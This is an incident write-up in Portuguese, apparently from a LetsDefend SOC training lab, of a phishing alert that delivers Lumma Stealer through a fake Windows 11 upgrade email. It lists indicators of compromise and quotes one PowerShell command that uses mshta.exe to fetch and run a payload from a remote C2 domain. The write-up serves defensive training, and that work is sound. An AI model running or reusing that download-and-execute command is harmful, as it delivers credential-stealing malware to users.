# SOC338 - Lumma Stealer - DLL Side-Loading via Click Fix Phishing

## 📋 Informações do Caso

| Campo | Valor |
|-------|-------|
| **EventID** | 316 |
| **Event Time** | Mar 13, 2025, 09:44 AM |
| **Rule** | SOC338 - Lumma Stealer - DLL Side-Loading via Click Fix Phishing |
| **Severity** | Critical |
| **Type** | Data Leakage / Malware |
| **Status** | True Positive (+5 Points) |
| **Playbook** | Not Completed |

---

## 🎯 Resumo do Alerta

O usuário `dylan@letsdefend.io` recebeu um email de phishing com assunto **"Upgrade your system to Windows 11 Pro for FREE"** do remetente `update@windows-update.site`. O email foi entregue com sucesso (Device Action: Allowed) e continha um link malicioso.

---

## 🔍 Investigação Realizada

### 1. Análise do Email

| Campo | Valor |
|-------|-------|
| **Remetente** | `update@windows-update.site` |
| **Destinatário** | `dylan@letsdefend.io` |
| **Assunto** | Upgrade your system to Windows 11 Pro for FREE |
| **IP do SMTP** | `132.232.40.201` |
| **Device Action** | Allowed (email entregue) |

### 2. Análise do Domínio

O domínio `windows-update.site` foi verificado no Threat Intel e confirmado como malicioso (11/93 vendors no VirusTotal), utilizando typosquatting para imitar domínios legítimos da Microsoft.

### 3. Execução Maliciosa

Foi encontrado nos logs do endpoint o seguinte comando PowerShell executado pelo usuário:

powershell C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -Command "mshta.exe https://overcoatpassably.shop/Z8UZbPyVpGfdRS/maloy.mp4


### 3. Análise do Malware e Infraestrutura
Técnica Utilizada: O comando abusou do utilitário legítimo do sistema operacional (mshta.exe) para mascarar e realizar o download do payload diretamente na memória, uma tática comum para evitar detecção por antivírus tradicionais (Living off the Land).

Malware Identificado: Lumma Stealer, um Infostealer projetado para roubar credenciais, dados de navegadores e informações sensíveis do sistema.

Servidor de Comando e Controle (C2): overcoatpassably.shop


